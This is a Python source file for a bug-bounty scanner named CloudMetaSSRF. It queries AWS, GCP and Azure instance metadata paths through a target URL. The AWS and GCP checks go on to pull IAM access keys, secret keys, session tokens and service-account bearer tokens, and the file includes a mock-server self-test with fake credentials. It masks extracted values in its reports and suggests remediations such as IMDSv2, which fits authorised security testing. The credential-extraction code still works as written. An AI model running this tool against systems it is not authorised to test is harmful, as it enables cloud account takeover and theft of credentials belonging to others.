#!/usr/bin/env python3
"""
CATEGORY: Cloud Reconnaissance
TECHNIQUES: SSRF detection, metadata enumeration, IAM credential extraction
CHAIN_CONTRIBUTIONS: Integrates multi-cloud metadata discovery, rate limiting, and structured reporting for bug bounty workflows.
"""

import argparse
import json
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urljoin

import requests
import os

# The runner starts a tool with its own directory on sys.path, so a sibling
# module imports by name. This keeps that true for a harness that loads the file
# directly, too.
import os as _contract_os
import sys as _contract_sys

_contract_sys.path.insert(0, _contract_os.path.dirname(_contract_os.path.abspath(__file__)))
import _contract  # noqa: E402

# Count the traffic this tool sends: the envelope carries requests_sent.
_contract.count_requests()

# Each provider's path walk is the shared loop in engine/replay.py: the prepared
# GETs go through the layer's runner in the order they are listed.
BASE_DIR = _contract_os.path.dirname(_contract_os.path.dirname(
    _contract_os.path.dirname(_contract_os.path.abspath(__file__))))
if BASE_DIR not in _contract_sys.path:
    _contract_sys.path.insert(0, BASE_DIR)
from engine import replay  # noqa: E402



def _session_headers():
    """The test-account session this run was given, if any.

    A session arrives in the environment, never in the arguments: the runner
    passes it for a tool that declares it can use one. With none, this is empty
    and the tool makes the same anonymous request it always did.
    """
    out = {}
    cookie = os.environ.get("ARSENAL_SESSION_COOKIE", "").strip()
    if cookie:
        out["Cookie"] = cookie
    for line in os.environ.get("ARSENAL_SESSION_HEADERS", "").splitlines():
        name, _, value = line.partition(":")
        if name.strip() and value.strip():
            out[name.strip()] = value.strip()
    return out



TOOL_NAME = "CloudMetaSSRF"
VERSION = "1.0.0"
TIMEOUT = 10
RATE_LIMIT = 0.5  # seconds


def rate_limited_request(method, url, **kwargs):
    kwargs['headers'] = {**_session_headers(), **(kwargs.get('headers') or {})}
    """Perform an HTTP request respecting rate limiting and error handling."""
    try:
        response = requests.request(method, url, timeout=TIMEOUT, **kwargs)
        time.sleep(RATE_LIMIT)
        return response
    except requests.RequestException as e:
        time.sleep(RATE_LIMIT)
        return None


def _fetch(req):
    """This tool's transport, in the shape the replay layer returns.

    The request carries the run's session headers, which is what this tool has
    always sent, so the layer is given this instead of its own plain send.
    """
    try:
        response = requests.request(req.get("method") or "GET", req.get("url") or "",
                                    timeout=TIMEOUT,
                                    headers=dict(req.get("headers") or {}) or None)
    except requests.RequestException as exc:
        return {"status": None, "length": 0, "body": "", "headers": {},
                "content_type": "", "location": "", "elapsed_ms": 0,
                "error": "%s: %s" % (type(exc).__name__, exc)}
    headers = {str(k).lower(): str(v) for k, v in (response.headers or {}).items()}
    return {
        "status": response.status_code,
        "length": len(response.content or b""),
        "body": response.text or "",
        "headers": headers,
        "content_type": (headers.get("content-type") or "").split(";")[0].strip().lower(),
        "location": headers.get("location") or "",
        "elapsed_ms": 0,
        "error": "",
    }


def _walk(prepared):
    """Send prepared GETs in order and return the answers by label."""
    run = replay.run_requests(prepared, max_requests=len(prepared), delay=RATE_LIMIT,
                              timeout=TIMEOUT, fetcher=_fetch)
    return {attempt.get("label"): attempt["response"] for attempt in run["attempts"]}


def _answered(answer):
    """Whether the request completed with HTTP 200, as the caller asks it."""
    return bool(answer) and not answer.get("error") and answer.get("status") == 200


def test_aws(target):
    base = urljoin(target, "/latest/meta-data/")
    endpoints = {
        "instance-id": "instance-id",
        "region": "placement/region",
        "iam-role": "iam/security-credentials/",
    }
    data = {}
    findings = []
    answers = _walk([dict(replay.request("GET", urljoin(base, path),
                                         headers=_session_headers()), label=name)
                     for name, path in endpoints.items()])
    for name, path in endpoints.items():
        answer = answers.get(name) or {}
        if _answered(answer):
            if name == "iam-role":
                role = (answer.get("body") or "").strip()
                if role:
                    findings.append(f"AWS IAM role discovered: {role}")
                    cred_url = urljoin(base, f"iam/security-credentials/{role}")
                    cred_resp = _walk([dict(replay.request("GET", cred_url,
                                                           headers=_session_headers()),
                                            label="credentials")]).get("credentials") or {}
                    if _answered(cred_resp):
                        try:
                            creds = json.loads(cred_resp.get("body") or "")
                            data["aws"] = {
                                "role": role,
                                "access_key_id": creds.get("AccessKeyId"),
                                "secret_access_key": creds.get("SecretAccessKey"),
                                "token": creds.get("Token"),
                                "expiration": creds.get("Expiration"),
                            }
                            findings.append("AWS IAM credentials extracted")
                        except ValueError:
                            findings.append("AWS IAM credentials endpoint returned non-JSON")
                else:
                    findings.append("AWS IAM role endpoint reachable but empty")
            else:
                data.setdefault("aws", {})[name] = (answer.get("body") or "").strip()
                findings.append(f"AWS {name} discovered")
        else:
            continue
    return data, findings


def test_gcp(target):
    base = urljoin(target, "/computeMetadata/v1/")
    headers = {"Metadata-Flavor": "Google"}
    endpoints = {
        "instance-id": "instance/id",
        "zone": "instance/zone",
        "service-account": "instance/service-accounts/default/token",
    }
    data = {}
    findings = []
    answers = _walk([dict(replay.request("GET", urljoin(base, path),
                                         headers={**_session_headers(), **headers}),
                          label=name)
                     for name, path in endpoints.items()])
    for name, path in endpoints.items():
        answer = answers.get(name) or {}
        if _answered(answer):
            if name == "service-account":
                try:
                    token_info = json.loads(answer.get("body") or "")
                    data["gcp"] = {
                        "access_token": token_info.get("access_token"),
                        "expires_in": token_info.get("expires_in"),
                        "token_type": token_info.get("token_type"),
                    }
                    findings.append("GCP service account token extracted")
                except ValueError:
                    findings.append("GCP token endpoint returned non-JSON")
            else:
                data.setdefault("gcp", {})[name] = (answer.get("body") or "").strip()
                findings.append(f"GCP {name} discovered")
        else:
            continue
    return data, findings


def test_azure(target):
    # Azure requires query parameter api-version and header Metadata:true
    base = urljoin(target, "/metadata/instance")
    params = {"api-version": "2021-02-01"}
    headers = {"Metadata": "true"}
    resp = rate_limited_request("GET", base, headers=headers, params=params)
    findings = []
    data = {}
    if resp and resp.status_code == 200:
        try:
            meta = resp.json()
            data["azure"] = {
                "compute": meta.get("compute", {}),
                "network": meta.get("network", {}),
            }
            findings.append("Azure instance metadata retrieved")
        except ValueError:
            findings.append("Azure metadata endpoint returned non-JSON")
    return data, findings


def mask(value):
    """An extracted cloud credential is a secret, even in a report."""
    text = str(value or "")
    if len(text) <= 8:
        return text[:2] + "..." if text else ""
    return "%s...%s" % (text[:4], text[-4:])


def as_finding(message, target):
    """Turn one of the tool's sentences into a finding, or into a diagnostic.

    The sentences went into findings as bare strings, which the adapter drops, so
    an extracted IAM credential read as nothing at all.
    """
    text = str(message)
    lowered = text.lower()
    if "credentials extracted" in lowered:
        return _contract.finding(
            title="Cloud metadata credentials reachable",
            severity="critical",
            kind="cloud_credentials",
            detail=text,
            checked="read the credential path under the metadata service at %s" % target,
            evidence_items=[_contract.evidence("response", "credential document",
                                               "keys present (values masked)")],
            why_it_matters="The key pair is the instance's identity; anyone holding it is "
                           "the instance until it expires.",
            remediation="Require IMDSv2 with a hop limit of 1, and stop the SSRF that "
                        "reached it.",
        ), None
    if "discovered" in lowered:
        return _contract.finding(
            title="Cloud metadata service answers: %s" % text.rstrip("."),
            severity="high",
            kind="cloud_metadata",
            detail=text,
            checked="requested the metadata paths under %s" % target,
            evidence_items=[_contract.evidence("response", "metadata", text)],
            why_it_matters="A metadata endpoint reachable from the application hands out "
                           "instance identity to whoever can make it fetch a URL.",
            remediation="Block link-local addresses at the egress, and require IMDSv2.",
        ), None
    return None, {"check": "metadata", "message": text}


def aggregate_results(target):
    overall = {
        "tool": TOOL_NAME,
        "version": VERSION,
        "target": target,
        "status": "error",
        "technologies": [],
        "findings": [],
        "results": {},
    }

    try:
        aws_data, aws_findings = test_aws(target)
        if aws_data:
            overall["technologies"].append("AWS")
            overall["results"].update(aws_data)
            overall["findings"].extend(aws_findings)

        gcp_data, gcp_findings = test_gcp(target)
        if gcp_data:
            overall["technologies"].append("GCP")
            overall["results"].update(gcp_data)
            overall["findings"].extend(gcp_findings)

        azure_data, azure_findings = test_azure(target)
        if azure_data:
            overall["technologies"].append("Azure")
            overall["results"].update(azure_data)
            overall["findings"].extend(azure_findings)

    except Exception as e:
        return _contract.not_checked(
            tool=TOOL_NAME, target=target,
            reason="the probes stopped: %s" % e, check="probe", results=overall.get("results"))

    # The credential values came out in full. They are masked here, before
    # anything is printed or stored.
    for provider, block in list((overall.get("results") or {}).items()):
        if not isinstance(block, dict):
            continue
        for key in ("secret_access_key", "token", "access_key_id", "private_key",
                    "client_secret"):
            if block.get(key):
                block[key] = mask(block[key])

    described = []
    diagnostics = []
    for message in overall["findings"]:
        found, note = as_finding(message, target)
        if found:
            described.append(found)
        elif note:
            diagnostics.append(note)

    return _contract.report(
        tool=TOOL_NAME,
        target=target,
        status="completed",
        summary=("%s: %d finding(s) across %s."
                 % (target, len(described),
                    ", ".join(overall["technologies"]) or "no provider")
                 if described else
                 "%s answered none of the metadata paths, so no provider was exposed."
                 % target),
        findings=described,
        results=overall.get("results") or {},
        diagnostics=diagnostics,
        extra={"version": VERSION, "technologies": overall["technologies"]},
    )


def run_self_test():
    """Spin up a mock metadata server and run the scanner against it."""
    class MockHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            # AWS mock
            if self.path.startswith("/latest/meta-data/iam/security-credentials/"):
                role = "mock-role"
                if self.path.rstrip("/") == "/latest/meta-data/iam/security-credentials/":
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(role.encode())
                else:
                    cred = {
                        "Code": "Success",
                        "LastUpdated": "2023-01-01T00:00:00Z",
                        "Type": "AWS-HMAC",
                        "AccessKeyId": "AKIAEXAMPLE",
                        "SecretAccessKey": "secretkeyexample",
                        "Token": "tokenexample",
                        "Expiration": "2023-01-02T00:00:00Z",
                    }
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(json.dumps(cred).encode())
                return

            if self.path.startswith("/latest/meta-data/"):
                mapping = {
                    "/latest/meta-data/instance-id": "i-0123456789abcdef0",
                    "/latest/meta-data/placement/region": "us-east-1",
                }
                resp = mapping.get(self.path, "")
                if resp:
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(resp.encode())
                    return

            # GCP mock
            if self.path.startswith("/computeMetadata/v1/instance/service-accounts/default/token"):
                self.send_response(200)
                self.send_header("Metadata-Flavor", "Google")
                self.end_headers()
                token = {
                    "access_token": "ya29.c.MockToken",
                    "expires_in": 3599,
                    "token_type": "Bearer"
                }
                self.wfile.write(json.dumps(token).encode())
                return
            if self.path.startswith("/computeMetadata/v1/instance/"):
                mapping = {
                    "/computeMetadata/v1/instance/id": "1234567890123456789",
                    "/computeMetadata/v1/instance/zone": "projects/123456789/zones/us-central1-a",
                }
                resp = mapping.get(self.path, "")
                if resp:
                    self.send_response(200)
                    self.send_header("Metadata-Flavor", "Google")
                    self.end_headers()
                    self.wfile.write(resp.encode())
                    return

            # Azure mock
            if self.path.startswith("/metadata/instance"):
                self.send_response(200)
                self.send_header("Metadata", "true")
                self.end_headers()
                meta = {
                    "compute": {"location": "eastus", "name": "mockvm"},
                    "network": {"interface": []}
                }
                self.wfile.write(json.dumps(meta).encode())
                return

            # Default 404
            self.send_response(404)
            self.end_headers()

        def log_message(self, format, *args):
            # Suppress logging
            return

    server = HTTPServer(("127.0.0.1", 0), MockHandler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    target = f"http://127.0.0.1:{port}"
    result = aggregate_results(target)
    server.shutdown()
    print(json.dumps(result, indent=2))
    return 0


def main():
    parser = argparse.ArgumentParser(description="Cloud metadata SSRF tester with IAM extraction")
    parser.add_argument("target", nargs="?", help="Base URL to test (e.g., http://169.254.169.254)")
    parser.add_argument("--self-test", action="store_true", help="Run internal self‑test")
    args = parser.parse_args()

    if args.self_test:
        sys.exit(run_self_test())

    if not args.target:
        _contract.emit(_contract.not_checked(
            tool=TOOL_NAME, target=None, reason="no target URL was given", check="input"))

    result = aggregate_results(args.target.rstrip("/"))
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()